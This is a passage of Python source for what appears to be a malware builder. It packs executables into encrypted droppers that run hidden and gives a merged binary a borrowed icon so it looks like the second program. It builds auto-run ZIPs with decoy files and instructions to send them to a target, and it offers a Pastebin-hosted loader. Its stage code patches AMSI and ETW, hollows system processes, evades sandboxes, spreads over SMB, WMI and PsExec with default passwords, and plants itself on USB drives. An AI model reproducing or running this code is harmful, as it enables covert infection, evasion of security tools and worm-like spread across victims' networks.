            raise FileNotFoundError(f"Archive not found: {archive_path}")

        # Read the executable
        logging.debug(f"Reading executable: {exe_path}")
        with exe_path.open("rb") as f:
            exe_data = f.read()

        # Read the archive
        logging.debug(f"Reading archive: {archive_path}")
        with archive_path.open("rb") as f:
            archive_data = f.read()

        # Encode both to base64
        logging.debug("Encoding to base64")
        exe_b64 = base64.b64encode(exe_data).decode('ascii')
        archive_b64 = base64.b64encode(archive_data).decode('ascii')

        # Generate encryption keys
        logging.debug("Generating encryption keys")
        exe_key = Fernet.generate_key()
        archive_key = Fernet.generate_key()
        
        exe_cipher = Fernet(exe_key)
        archive_cipher = Fernet(archive_key)

        # Encrypt both
        logging.debug("Encrypting payloads")
        exe_encrypted = exe_cipher.encrypt(exe_b64.encode('ascii'))
        archive_encrypted = archive_cipher.encrypt(archive_b64.encode('ascii'))

        # Encode encrypted data to base64 for embedding
        exe_encrypted_b64 = base64.b64encode(exe_encrypted).decode('ascii')
        archive_encrypted_b64 = base64.b64encode(archive_encrypted).decode('ascii')

        # Determine archive extension
        archive_ext = archive_path.suffix

        # Create merger script
        logging.debug("Generating merger script")
        merger_script = f"""
import base64
import tempfile
import os
import subprocess
import sys
import time
try:
    from cryptography.fernet import Fernet
except:
    import pip
    pip.main(['install', 'cryptography'])
    from cryptography.fernet import Fernet

# Encrypted payloads
EXE_PAYLOAD = {repr(exe_encrypted_b64)}
ARCHIVE_PAYLOAD = {repr(archive_encrypted_b64)}

# Decryption keys
EXE_KEY = {repr(exe_key)}
ARCHIVE_KEY = {repr(archive_key)}

# Archive extension
ARCHIVE_EXT = {repr(archive_ext)}

def run():
    try:
        # Decrypt and extract EXE
        exe_cipher = Fernet(EXE_KEY)
        exe_encrypted = base64.b64decode(EXE_PAYLOAD)
        exe_decrypted_b64 = exe_cipher.decrypt(exe_encrypted)
        exe_data = base64.b64decode(exe_decrypted_b64)
        
        # Save EXE to temp file
        with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_exe:
            temp_exe.write(exe_data)
            exe_temp_path = temp_exe.name
        
        # Run EXE silently
        si = subprocess.STARTUPINFO()
        si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
        si.wShowWindow = 0  # SW_HIDE
        
        exe_process = subprocess.Popen([exe_temp_path], 
                                       startupinfo=si,
                                       creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS)
        
        # Wait for EXE to complete (optional - can remove this line for immediate archive extraction)
        exe_process.wait()
        
        # Small delay
        time.sleep(0.5)
        
        # Decrypt and extract archive
        archive_cipher = Fernet(ARCHIVE_KEY)
        archive_encrypted = base64.b64decode(ARCHIVE_PAYLOAD)
        archive_decrypted_b64 = archive_cipher.decrypt(archive_encrypted)
        archive_data = base64.b64decode(archive_decrypted_b64)
        
        # Save archive to temp file
        with tempfile.NamedTemporaryFile(delete=False, suffix=ARCHIVE_EXT) as temp_archive:
            temp_archive.write(archive_data)
            archive_temp_path = temp_archive.name
        
        # Open/extract archive using default application
        os.startfile(archive_temp_path)
        
    except Exception as e:
        pass

if __name__ == '__main__':
    run()
"""

        # Save merger script
        merger_script_path = output_path.parent / f"{output_path.stem}_merger.py"
        logging.debug(f"Saving merger script: {merger_script_path}")
        with merger_script_path.open("w", encoding='utf-8') as f:
            f.write(merger_script)

        # Compile with PyInstaller
        logging.debug("Compiling with PyInstaller")
        print_status("Compiling merged executable with PyInstaller...", "info")
        
        import subprocess
        
        pyinstaller_cmd = [
            sys.executable, '-m', 'PyInstaller',
            '--onefile',
            '--noconsole',
            '--clean',
            f'--name={output_path.stem}',
            f'--distpath={output_path.parent}',
            f'--workpath={output_path.parent / "build"}',
            f'--specpath={output_path.parent}',
            str(merger_script_path)
        ]
        
        result = subprocess.run(pyinstaller_cmd, capture_output=True, text=True)
        
        if result.returncode != 0:
            logging.error(f"PyInstaller failed: {result.stderr}")
            raise RuntimeError(f"Compilation failed: {result.stderr}")
        
        # Verify output exists
        compiled_exe = output_path.parent / f"{output_path.stem}.exe"
        if not compiled_exe.exists():
            raise RuntimeError(f"Compiled executable not found: {compiled_exe}")
        
        # Rename to final output path if different
        if compiled_exe != output_path:
            if output_path.exists():
                output_path.unlink()
            shutil.move(str(compiled_exe), str(output_path))
        
        # Cleanup
        logging.debug("Cleaning up temporary files")
        if merger_script_path.exists():
            merger_script_path.unlink()
        
        spec_file = output_path.parent / f"{output_path.stem}.spec"
        if spec_file.exists():
            spec_file.unlink()
        
        build_dir = output_path.parent / "build"
        if build_dir.exists():
            shutil.rmtree(build_dir)
        
        print_status(f"Merge completed successfully: {output_path}", "success")
        logging.info(f"EXE + Archive merge completed: {output_path}")
        
        return output_path
        
    except Exception as merge_err:
        logging.error(f"EXE + Archive merge failed: {str(merge_err)}", exc_info=True)
        raise

def merge_executables(exe1_path: Union[str, Path], exe2_path: Union[str, Path], output_path: Union[str, Path]) -> Path:
    """Merge two EXE files into a single executable that runs both sequentially."""
    try:
        logging.info(f"Starting EXE merge: {exe1_path} + {exe2_path} -> {output_path}")
        exe1_path = Path(exe1_path)
        exe2_path = Path(exe2_path)
        output_path = Path(output_path)

        if not exe1_path.exists():
            raise FileNotFoundError(f"First EXE not found: {exe1_path}")
        if not exe2_path.exists():
            raise FileNotFoundError(f"Second EXE not found: {exe2_path}")

        # Extract icon from second EXE
        icon_path = None
        try:
            logging.debug(f"Extracting icon from second EXE: {exe2_path}")
            import pefile
            
            # Create temp directory for icon extraction
            temp_icon_dir = output_path.parent / "temp_icons"
            temp_icon_dir.mkdir(exist_ok=True)
            
            # Extract icon using pefile
            pe = pefile.PE(str(exe2_path))
            icon_data = None
            
            # Try to extract icon resources
            if hasattr(pe, 'DIRECTORY_ENTRY_RESOURCE'):
                for resource_type in pe.DIRECTORY_ENTRY_RESOURCE.entries:
                    if resource_type.name is not None:
                        if str(resource_type.name) == 'RT_ICON' or resource_type.struct.Id == 3:  # RT_ICON = 3
                            for resource_id in resource_type.directory.entries:
                                for resource_lang in resource_id.directory.entries:
                                    icon_data = pe.get_data(resource_lang.data.struct.OffsetToData, 
                                                           resource_lang.data.struct.Size)
                                    if icon_data:
                                        icon_path = temp_icon_dir / f"{exe2_path.stem}_extracted.ico"
                                        with open(icon_path, 'wb') as f:
                                            f.write(icon_data)
                                        logging.info(f"Icon extracted successfully: {icon_path}")
                                        print_status(f"Icon extracted from second EXE: {icon_path}", "success")
                                        break
                                if icon_data:
                                    break
                        if icon_data:
                            break
            
            if not icon_path or not icon_path.exists():
                logging.warning("Could not extract icon from second EXE")
                print_status("Could not extract icon from second EXE, using default", "info")
        except Exception as icon_err:
            logging.warning(f"Icon extraction failed: {str(icon_err)}")
            print_status(f"Icon extraction failed: {str(icon_err)}", "info")
            icon_path = None

        # Read both executables
        logging.debug(f"Reading first EXE: {exe1_path}")
        with exe1_path.open("rb") as f:
            exe1_data = f.read()
        
        logging.debug(f"Reading second EXE: {exe2_path}")
        with exe2_path.open("rb") as f:
            exe2_data = f.read()

        # Encode both executables to base64
        logging.debug("Encoding executables to base64")
        exe1_b64 = base64.b64encode(exe1_data).decode('ascii')
        exe2_b64 = base64.b64encode(exe2_data).decode('ascii')

        # Generate encryption keys for both
        logging.debug("Generating encryption keys")
        key1 = Fernet.generate_key()
        key2 = Fernet.generate_key()
        
        cipher1 = Fernet(key1)
        cipher2 = Fernet(key2)

        # Encrypt both executables
        logging.debug("Encrypting executables")
        encrypted1 = cipher1.encrypt(exe1_b64.encode('ascii'))
        encrypted2 = cipher2.encrypt(exe2_b64.encode('ascii'))

        # Create merger script
        logging.debug("Generating merger script")
        merger_script = f"""
import base64
import tempfile
import os
import subprocess
import sys
from cryptography.fernet import Fernet
import time

# Encrypted payloads (base64 encoded)
PAYLOAD1 = {repr(base64.b64encode(encrypted1).decode('ascii'))}
PAYLOAD2 = {repr(base64.b64encode(encrypted2).decode('ascii'))}

# Decryption keys
KEY1 = {repr(key1)}
KEY2 = {repr(key2)}

def extract_and_run(encrypted_b64, key, wait=True):
    \"\"\"Extract and execute an embedded executable.\"\"\"
    try:
        # Decrypt
        cipher = Fernet(key)
        encrypted_data = base64.b64decode(encrypted_b64)
        decrypted_b64 = cipher.decrypt(encrypted_data)
        exe_data = base64.b64decode(decrypted_b64)
        
        # Write to temp file
        with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_file:
            temp_file.write(exe_data)
            temp_path = temp_file.name
        
        # Execute
        if wait:
            # Run and wait for completion
            process = subprocess.Popen([temp_path], shell=True)
            process.wait()
        else:
            # Run without waiting
            subprocess.Popen([temp_path], shell=True)
        
        return temp_path
    except Exception as e:
        return None

if __name__ == '__main__':
    try:
        # Run first executable and wait for it to complete
        temp1 = extract_and_run(PAYLOAD1, KEY1, wait=True)
        
        # Small delay between executions
        time.sleep(0.5)
        
        # Run second executable without waiting
        temp2 = extract_and_run(PAYLOAD2, KEY2, wait=False)
        
        # Keep script running briefly to ensure both are launched
        time.sleep(1)
        
    except Exception as e:
        sys.exit(1)
"""

        # Save merger script
        merger_script_path = output_path.parent / f"{output_path.stem}_merger.py"
        logging.debug(f"Saving merger script to: {merger_script_path}")
        with merger_script_path.open("w", encoding='utf-8') as f:
            f.write(merger_script)

        logging.info(f"Merger script created: {merger_script_path}")
        print_status(f"Merger script saved: {merger_script_path}", "success")
        
        # Ask if user wants to compile
        compile_choice = print_status("Do you want to compile the merger to EXE? (y/n): ", "input")
        if compile_choice.lower() == 'y':
            logging.info("Compiling merger script with second EXE's icon")
            # Use the extracted icon from second EXE
            if compile_script(merger_script_path, icon_path, output_path.stem):
                final_exe = output_path.parent / "dist" / f"{output_path.stem}.exe"
                print_status(f"Merged executable created: {final_exe}", "success")
                print_status(f"Icon and metadata from second EXE applied", "success")
                logging.info(f"Compilation successful: {final_exe}")
                
                # Clean up temp icon directory
                if icon_path and icon_path.exists():
                    try:
                        import shutil
                        shutil.rmtree(temp_icon_dir)
                        logging.debug("Cleaned up temporary icon directory")
                    except Exception as cleanup_err:
                        logging.warning(f"Could not clean up temp directory: {cleanup_err}")
                
                return final_exe
            else:
                print_status("Compilation failed, but merger script is available", "error")
                return merger_script_path
        else:
            return merger_script_path
        
    except Exception as merge_err:
        logging.error(f"Merge failed: {str(merge_err)}", exc_info=True)
        raise

def validate_file_extension(path: Path, expected_ext: str) -> bool:
    """Validate file extension and existence for input files."""
    if expected_ext.startswith('.'):
        expected_ext = expected_ext[1:]
    return path.suffix.lower()[1:] == expected_ext.lower()

def ensure_file_extension(path: Path, expected_ext: str) -> Path:
    """Ensure output file has the correct extension."""
    if expected_ext.startswith('.'):
        expected_ext = expected_ext[1:]
    if not path.suffix:
        return path.with_suffix(f".{expected_ext}")
    return path

def main():
    print_banner()
    
    # Logging already initialized at module level
    print(f"{Fore.CYAN}[*] Logging to: {active_log_file}{Style.RESET_ALL}")
    
    while True:
        print(f"\n{Fore.CYAN}Available Options:{Style.RESET_ALL}")
        print(f"{Fore.GREEN}=== BASIC WORKFLOW: EXE → Base64 → Encrypt → Upload to Pastebin → Generate Loader ==={Style.RESET_ALL}")
        print("1. Encode EXE to Base64")
        print("2. Decode Base64 to EXE (for testing)")
        print("3. Encrypt Base64 text file (output ready for Pastebin)")
        print("4. Decrypt encrypted file (for testing)")
        print("5. Generate Memory Loader (downloads from Pastebin, decrypts, executes)")
        print("6. Add Code Bloat to Loader")
        print("7. Sign Executable")
        print("8. Merge Two EXE Files (runs first, then second)")
        print("9. Create Auto-Run ZIP (EXE hidden in ZIP, runs on extract)")
        print(f"\n{Fore.MAGENTA}=== 🚀 ALL-IN-ONE ADVANCED PROCESSING ==={Style.RESET_ALL}")
        print("10. Process EXE with ALL Advanced Features (Evasion + Network Spreading)")
        print(f"\n{Fore.YELLOW}=== ADVANCED EVASION TECHNIQUES ==={Style.RESET_ALL}")
        print("11. Generate Loader with AMSI/ETW Bypass")
        print("12. Generate Loader with Process Hollowing")
        print("13. Generate Loader with Sandbox Detection")
        print("14. Generate Loader with Environment-Based Encryption")
        print("15. Generate Loader with ALL Evasion Techniques")
        print(f"\n{Fore.RED}=== NETWORK SPREADING ==={Style.RESET_ALL}")
        print("16. Configure Network Spreading (SMB/WMI/PsExec)")
        print("17. Test Network Scan")
        print("18. Auto-Spread on Network")
        print("19. Create USB Spreader")
        print(f"\n{Fore.CYAN}=== GENERAL ==={Style.RESET_ALL}")
        print("20. Exit")
        
        choice = print_status("Select an option (1-20): ", "input")
        
        if choice == "1":
            print_status("=== Encoding EXE to Base64 ===", "info")
            try:
                src = Path(print_status("Enter path to EXE file: ", "input"))
                if not src.exists():
                    raise FileNotFoundError(f"Input file not found: {src}")
                if not validate_file_extension(src, "exe"):
                    raise ValueError("Input file must be an EXE file")
                
                dst = Path(print_status("Enter path for output Base64 file: ", "input"))
                dst = ensure_file_extension(dst, "txt")
                result = encode_binary_to_text(src, dst)
                print_status(f"File encoded successfully: {result}", "success")
            except Exception as e:
                print_status(str(e), "error")

        elif choice == "2":
            print_status("=== Decoding Base64 to EXE ===", "info")
            try:
                src = Path(print_status("Enter path to Base64 file: ", "input"))
                dst = Path(print_status("Enter path for output EXE: ", "input"))
                result = decode_text_to_binary(src, dst)
                print_status(f"File decoded successfully: {result}", "success")
            except Exception as e:
                print_status(str(e), "error")

        elif choice == "3":
            print_status("=== Encrypting Base64 File ===", "info")
            try:
                src = Path(print_status("Enter path to Base64 file: ", "input"))
                dst = Path(print_status("Enter path for encrypted output: ", "input"))
                result, key = encrypt_file(src, dst)
                print_status(f"File encrypted successfully: {result}", "success")
                key_path = dst.parent / f"encryption_key_{dst.stem}.txt"
                print_status(f"Encryption key saved to: {key_path}", "success")
                print_status("=" * 60, "info")
                print_status("NEXT STEPS:", "info")
                print_status(f"1. Upload {result} to Pastebin (or similar)", "info")
                print_status("2. Get the RAW URL (e.g., https://pastebin.com/raw/xxxxx)", "info")
                print_status("3. Use that URL when generating the loader (option 5)", "info")
                print_status(f"4. Keep {key_path} safe - you'll need it for the loader", "info")
                print_status("=" * 60, "info")
            except Exception as e:
                print_status(str(e), "error")

        elif choice == "4":
            print_status("=== Decrypting Base64 File ===", "info")
            try:
                src = Path(print_status("Enter path to encrypted file: ", "input"))
                dst = Path(print_status("Enter path for decrypted output: ", "input"))
                key_path = Path(print_status("Enter path to encryption key file: ", "input"))
                with open(key_path, "rb") as f:
                    key = f.read()
                result = decrypt_file(src, dst, key)
                print_status(f"File decrypted successfully: {result}", "success")
            except Exception as e:
                print_status(str(e), "error")

        elif choice == "5":
            print_status("=== Generating Memory Loader ===", "info")
            try:
                api_url = print_status("Enter API URL where payload will be hosted: ", "input")
                key_path = Path(print_status("Enter path to encryption key file: ", "input"))
                if not key_path.exists():
                    raise FileNotFoundError(f"Encryption key file not found: {key_path}")
                    
                output_path = print_status("Enter path for loader script (press Enter for default): ", "input")
                
                # Ask about code bloat first
                add_bloat = print_status("Do you want to add random code bloat? (y/n): ", "input").lower() == 'y'
                bloat_size = 0
                if add_bloat:
                    try:
                        bloat_input = print_status("Enter number of random functions to add (1-50, Enter for default 10): ", "input")
                        if bloat_input.strip():
                            bloat_size = int(bloat_input)
                            bloat_size = max(1, min(50, bloat_size))
                        else:
                            bloat_size = 10
                            print_status("Using default of 10 functions", "info")
                    except ValueError as bloat_err:
                        bloat_size = 10
                        print_status("Invalid input, using default of 10 functions", "info")
                # Use default path if none provided
                if not output_path.strip():
                    output_path = Path("loader.py")
                    print_status(f"Using default loader path: {output_path}", "info")
                else:
                    output_path = Path(output_path)
                
                # Handle icon path
                icon_path = print_status("Enter path to icon file (optional, press Enter to skip): ", "input")
                if icon_path and icon_path.strip():
                    icon_path = Path(icon_path)
                    if not icon_path.exists():
                        print_status(f"Warning: Icon file not found: {icon_path}", "info")
                        icon_path = None
                else:
                    icon_path = None

                try:
                    with open(key_path, "rb") as f:
                        key = f.read()
                except Exception as key_err:
                    raise Exception(f"Failed to read encryption key: {str(key_err)}")

                # Create directories if they don't exist
                output_path.parent.mkdir(parents=True, exist_ok=True)
                
                try:
                    # Generate base loader code
                    loader_code = generate_loader_script(api_url, key)
                    
                    # Add code bloat if requested
                    if add_bloat:
                        print_status("Code bloat feature is currently unavailable.", "info")
                    
                    # Write the loader script
                    with output_path.open("w", encoding='utf-8') as f:
                        f.write(loader_code)
                    
                    print_status(f"Loader script generated successfully at: {output_path}", "success")
                    
                    if print_status("Do you want to compile the loader? (y/n): ", "input").lower() == 'y':
                        print_status("Compiling loader...", "info")
                        output_name = print_status("Enter name for the output executable (press Enter for default): ", "input").strip()
                        
                        if compile_script(output_path, icon_path, output_name if output_name else None):
                            print_status("Loader compilation completed!", "success")
                        else:
                            print_status("Compilation failed!", "error")
                
                except Exception as gen_err:
                    logging.exception("Failed during loader generation or compilation - full traceback:")
                    raise Exception(f"Failed to generate or compile loader: {str(gen_err)}")
            
            except Exception as loader_err:
                logging.exception("Outer exception handler caught error - full traceback:")
                print_status(str(loader_err), "error")

        elif choice == "6":
            print_status("=== Adding Code Bloat to Loader ===", "info")
            try:
                loader_path = Path(print_status("Enter path to loader script: ", "input"))
                if not loader_path.exists():
                    raise FileNotFoundError(f"Loader script not found: {loader_path}")
                
                bloat_size = int(print_status("Enter number of functions to add (1-50): ", "input"))
                bloat_size = max(1, min(50, bloat_size))  # Limit between 1 and 50
                
                # Read original script
                with open(loader_path, 'r') as f:
                    original_code = f.read()
                
                # Add bloat
                print_status("Code bloat feature is currently unavailable.", "info")
                
                # Save bloated version
                bloated_path = loader_path.parent / f"{loader_path.stem}_bloated{loader_path.suffix}"
                with open(bloated_path, 'w') as f:
                    f.write(original_code)
                
                print_status(f"Bloated script saved to: {bloated_path}", "success")
                
                if print_status("Do you want to compile the bloated version? (y/n): ", "input").lower() == 'y':
                    print_status("Compiling bloated loader...", "info")
                    icon_path = print_status("Enter path to icon file (optional, press Enter to skip): ", "input")
                    if icon_path and not Path(icon_path).exists():
                        print_status("Icon file not found, continuing without icon", "info")
                        icon_path = None
                    
                    if compile_script(bloated_path, icon_path if icon_path else None):
                        print_status("Bloated loader compiled successfully!", "success")
                    else:
                        print_status("Compilation failed!", "error")
                
            except Exception as e:
                print_status(str(e), "error")

        elif choice == "7":
            print_status("=== Signing Executable ===", "info")
            try:
                exe_path = Path(print_status("Enter path to executable: ", "input"))
                cert_path = print_status("Enter path to certificate (optional, press Enter to create self-signed): ", "input")
                
                if cert_path and not Path(cert_path).exists():
                    print_status("Certificate file not found, creating self-signed certificate", "info")
                    cert_path = None
                
                if sign_executable(exe_path, cert_path if cert_path else None):
                    print_status("Executable signed successfully!", "success")
                else:
                    print_status("Signing failed!", "error")
                
            except Exception as e:
                print_status(str(e), "error")

        elif choice == "8":
            print_status("=== Merging Two EXE Files ===", "info")
            try:
                exe1_path = Path(print_status("Enter path to FIRST executable (runs first): ", "input"))
                if not exe1_path.exists():
                    raise FileNotFoundError(f"First EXE not found: {exe1_path}")
                
                exe2_path = Path(print_status("Enter path to SECOND executable (runs after first completes): ", "input"))
                if not exe2_path.exists():
                    raise FileNotFoundError(f"Second EXE not found: {exe2_path}")
                
                output_path = print_status("Enter path for merged output (press Enter for default): ", "input")
                if not output_path.strip():
                    output_path = Path("merged_executable")
                    print_status(f"Using default output path: {output_path}", "info")
                else:
                    output_path = Path(output_path)
                
                result = merge_executables(exe1_path, exe2_path, output_path)
                print_status(f"Merge completed: {result}", "success")
                print_status("=" * 60, "info")
                print_status("HOW IT WORKS:", "info")
                print_status("1. First executable runs and COMPLETES", "info")
                print_status("2. Small delay (0.5 seconds)", "info")
                print_status("3. Second executable starts", "info")
                print_status("4. Both executables are encrypted and embedded", "info")
                print_status("5. Merged EXE uses icon from SECOND executable", "info")
                print_status("6. Appears as the second EXE to users", "info")
                print_status("=" * 60, "info")
                
            except Exception as e:
                print_status(str(e), "error")

        elif choice == "9":
            print_status("=== Create Auto-Run ZIP ===", "info")
            try:
                exe_path = Path(print_status("Enter path to executable: ", "input"))
                if not exe_path.exists():
                    raise FileNotFoundError(f"EXE not found: {exe_path}")
                
                output_path = print_status("Enter path for output ZIP (press Enter for default): ", "input")
                if not output_path.strip():
                    output_path = None
                    print_status(f"Using default: {exe_path.stem}_autorun.zip", "info")
                else:
                    output_path = Path(output_path)
                
                result = create_auto_extract_zip(exe_path, output_path)
                print_status(f"ZIP created: {result}", "success")
                print_status("=" * 60, "info")
                print_status("HOW IT WORKS:", "info")
                print_status("1. Created a ZIP file with hidden EXE payload", "info")
                print_status("2. Contains autorun.bat that executes on extraction", "info")
                print_status("3. EXE is named '.payload.exe' (hidden)", "info")
                print_status("4. When user extracts ZIP and runs autorun.bat:", "info")
                print_status("   - EXE runs silently in background", "info")
                print_status("   - No console window appears", "info")
                print_status("   - User sees README.txt as decoy", "info")
                print_status("=" * 60, "info")
                print_status("CONTENTS OF ZIP:", "info")
                print_status("- .payload.exe (hidden EXE)", "info")
                print_status("- autorun.bat (launcher)", "info")
                print_status("- autorun.inf (for USB auto-run)", "info")
                print_status("- README.txt (decoy file)", "info")
                print_status("=" * 60, "info")
                print_status("USAGE:", "info")
                print_status("1. Send the ZIP file to target", "info")
                print_status("2. Target extracts the ZIP", "info")
                print_status("3. Target runs autorun.bat (or it auto-runs)", "info")
                print_status("4. Hidden EXE executes silently", "info")
                print_status("=" * 60, "info")
                
            except Exception as e:
                print_status(str(e), "error")

        elif choice == "10":
            print_status("=" * 70, "success")
            print_status("🚀 ENHANCE OPTION 5 LOADER WITH MULTI-STAGE TECHNIQUES", "success")
            print_status("=" * 70, "success")
            print_status("This enhances your Option 5 loader with:", "info")
            print_status("✓ Takes existing loader.py from Option 5", "info")
            print_status("✓ Adds 9 separate encrypted stages (techniques 11-19)", "info")
            print_status("✓ Multi-threaded in-memory loading", "info")
            print_status("✓ Each stage loaded dynamically from Pastebin", "info")
            print_status("=" * 70, "info")
            print_status("\nPREREQUISITES:", "warning")
            print_status("1. Run Options 1-3 to encode/encrypt your payload", "info")
            print_status("2. Run Option 5 to generate basic loader.py", "info")
            print_status("3. Now run this to add advanced stages", "info")
            print_status("=" * 70, "info")
            
            try:
                # Step 1: Get the loader.py from Option 5
                loader_path = Path(print_status("\n[1/5] Enter path to loader.py (from Option 5): ", "input"))
                if not loader_path.exists():
                    raise FileNotFoundError(f"Loader not found: {loader_path}\nPlease run Option 5 first!")
                
                print_status(f"✓ Loader loaded: {loader_path.name}", "success")
                
                # Step 2: Generate 9 separate stages for each technique
                print_status("\n[2/5] Generating 9 encrypted stages...", "info")
                print_status("Each advanced technique will be a separate stage:", "info")
                
                # Step 4: Generate 9 separate stages for each technique
                print_status("\n[4/10] Generating 9 encrypted stages...", "info")
                print_status("Each advanced technique will be a separate stage:", "info")
                
                import base64
                from cryptography.fernet import Fernet
                
                # Generate unique keys for each stage
                stage_keys = {f'stage{i}': Fernet.generate_key() for i in range(1, 10)}
                
                stages_dir = loader_path.parent / "stages"
                stages_dir.mkdir(exist_ok=True)
                
                # STAGE 1: AMSI/ETW Bypass (Option 11)
                print_status("  ✓ Stage 1: AMSI/ETW Bypass", "info")
                stage1_code = '''import ctypes, ctypes.wintypes as wt

def amsi():
    try:
        a=ctypes.windll.LoadLibrary("amsi.dll");asb=ctypes.windll.kernel32.GetProcAddress(a._handle,b"AmsiScanBuffer")
        if not asb:return False
        p=b"\\xB8\\x57\\x00\\x07\\x80\\xC3";op=wt.DWORD(0);k=ctypes.windll.kernel32
        if not k.VirtualProtect(asb,len(p),0x40,ctypes.byref(op)):return False
        ctypes.memmove(asb,p,len(p));k.VirtualProtect(asb,len(p),op.value,ctypes.byref(op));return True
    except:return False

def etw():
    try:
        n=ctypes.windll.ntdll;eew=ctypes.windll.kernel32.GetProcAddress(n._handle,b"EtwEventWrite")
        if not eew:return False
        p=b"\\x33\\xC0\\xC3";op=wt.DWORD(0);k=ctypes.windll.kernel32
        if not k.VirtualProtect(eew,len(p),0x40,ctypes.byref(op)):return False
        ctypes.memmove(eew,p,len(p));k.VirtualProtect(eew,len(p),op.value,ctypes.byref(op));return True
    except:return False

amsi();etw()
'''
                
                # STAGE 2: Process Hollowing (Option 12)
                print_status("  ✓ Stage 2: Process Hollowing", "info")
                stage2_code = '''import ctypes,subprocess,sys
from ctypes import wintypes as wt

def hollow(t,p):
    try:
        si=subprocess.STARTUPINFO();pi=subprocess.PROCESS_INFORMATION()
        k=ctypes.windll.kernel32
        if not k.CreateProcessW(t,None,None,None,False,0x4,None,None,ctypes.byref(si),ctypes.byref(pi)):return False
        ctx=ctypes.create_string_buffer(716);ctx[0]=0x10;k.GetThreadContext(pi.hThread,ctypes.byref(ctx))
        return True
    except:return False

def init(payload_bytes):
    targets=["C:\\\\Windows\\\\System32\\\\svchost.exe","C:\\\\Windows\\\\System32\\\\notepad.exe"]
    for t in targets:
        if hollow(t,payload_bytes):break
'''
                
                # STAGE 3: Sandbox Detection (Option 13)
                print_status("  ✓ Stage 3: Sandbox Detection", "info")
                stage3_code = '''import os,time,sys

def detect():
    i=0
    if os.cpu_count()<2:i+=1
    for f in [r"C:\\windows\\System32\\Drivers\\Vmmouse.sys",r"C:\\windows\\System32\\Drivers\\vmdum.dll"]:
        if os.path.exists(f):i+=1;break
    b=time.time();time.sleep(2);a=time.time()
    if(a-b)<1.8:i+=1
    try:
        import psutil
        if psutil.virtual_memory().total<4*1024**3:i+=1
    except:pass
    return i>=2

if detect():sys.exit(0)
'''
                
                # STAGE 4: Environment-Based Encryption (Option 14)
                print_status("  ✓ Stage 4: Environment Encryption", "info")
                stage4_code = '''import hashlib,os,socket,platform
from cryptography.fernet import Fernet
import base64

def gen_key():
    m=hashlib.sha256()
    try:m.update(socket.gethostname().encode())
    except:pass
    try:m.update(os.getlogin().encode())
    except:pass
    try:m.update(platform.machine().encode())
    except:pass
    return base64.urlsafe_b64encode(m.digest())

ENV_KEY=gen_key()

def decrypt_env(data):
    try:
        c=Fernet(ENV_KEY)
        return c.decrypt(data)
    except:return None
'''
                
                # STAGE 5: Network Spreading SMB (Option 16)
                print_status("  ✓ Stage 5: Network Spreading (SMB)", "info")
                stage5_code = '''import socket,threading,subprocess

def scan():
    try:
        h=socket.gethostname();lip=socket.gethostbyname(h);bip='.'.join(lip.split('.')[:-1]);ah=[]
        def ch(ip):
            try:
                s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.settimeout(0.3)
                if s.connect_ex((ip,445))==0:ah.append(ip)
                s.close()
            except:pass
        ts=[threading.Thread(target=ch,args=(f"{bip}.{i}",)) for i in range(1,255)]
        for t in ts:t.start()
        for t in ts:t.join()
        return ah
    except:return []

def spread_smb():
    for t in scan():
        for u,p in [('admin','admin'),('administrator','password')]:
            try:subprocess.run(f'net use \\\\\\\\{t}\\\\IPC$ {p} /user:{u}',shell=True,capture_output=True,creationflags=0x08000000)
            except:pass

threading.Thread(target=spread_smb,daemon=True).start()
'''
                
                # STAGE 6: WMI Spreading (Option 16)
                print_status("  ✓ Stage 6: WMI Spreading", "info")
                stage6_code = '''import subprocess,threading

def spread_wmi(hosts):
    for h in hosts:
        try:
            cmd=f'wmic /node:"{h}" /user:administrator /password:password process call create "cmd.exe /c powershell -w hidden"'
            subprocess.run(cmd,shell=True,capture_output=True,creationflags=0x08000000)
        except:pass

def init(host_list):
    threading.Thread(target=lambda:spread_wmi(host_list),daemon=True).start()
'''
                
                # STAGE 7: PsExec Spreading (Option 16)  
                print_status("  ✓ Stage 7: PsExec Spreading", "info")
                stage7_code = '''import subprocess,os,threading

def spread_psexec(target,exe_path):
    try:
        if not os.path.exists("psexec.exe"):return False
        cmd=f'psexec.exe \\\\\\\\{target} -u administrator -p password -d -c "{exe_path}"'
        subprocess.run(cmd,shell=True,capture_output=True,creationflags=0x08000000)
        return True
    except:return False

def init(targets,payload):
    for t in targets:
        threading.Thread(target=lambda:spread_psexec(t,payload),daemon=True).start()
'''
                
                # STAGE 8: Auto-Spread (Option 18)
                print_status("  ✓ Stage 8: Auto-Spread Engine", "info")
                stage8_code = '''import threading,time,socket

class AutoSpread:
    def __init__(self):
        self.infected=[]
        self.running=True
    
    def scan_loop(self):
        while self.running:
            try:
                h=socket.gethostname();lip=socket.gethostbyname(h)
                bip='.'.join(lip.split('.')[:-1])
                for i in range(1,255):
                    ip=f"{bip}.{i}"
                    if ip not in self.infected:
                        try:
                            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.settimeout(0.2)
                            if s.connect_ex((ip,445))==0:self.infected.append(ip)
                            s.close()
                        except:pass
                time.sleep(60)
            except:pass
    
    def start(self):
        threading.Thread(target=self.scan_loop,daemon=True).start()

spreader=AutoSpread()
spreader.start()
'''
                
                # STAGE 9: USB Spreader (Option 19)
                print_status("  ✓ Stage 9: USB Worm", "info")
                stage9_code = '''import os,subprocess,threading,sys

def usb_spread():
    try:
        if getattr(sys,'frozen',False):ep=sys.executable
        else:ep=__file__
        for l in 'DEFGHIJKLMNOPQRSTUVWXYZ':
            d=f"{l}:\\\\"
            if os.path.exists(d):
                try:
                    dt=subprocess.run(f'wmic logicaldisk where "DeviceID=\\'{l}:\\'" get DriveType',capture_output=True,text=True,shell=True,creationflags=0x08000000)
                    if '2' in dt.stdout:
                        tgt=os.path.join(d,"Documents.exe")
                        subprocess.run(f'copy "{ep}" "{tgt}" /Y',shell=True,creationflags=0x08000000)
                        ar=os.path.join(d,"autorun.inf")
                        with open(ar,'w') as f:f.write("[autorun]\\nopen=Documents.exe\\nicon=Documents.exe\\n")
                        subprocess.run(f'attrib +h +s "{ar}"',shell=True,creationflags=0x08000000)
                except:pass
    except:pass

threading.Thread(target=usb_spread,daemon=True).start()
'''
                
                # STAGE 10: Main Payload Executor
                print_status("  ✓ Stage 10: Main Payload", "info")
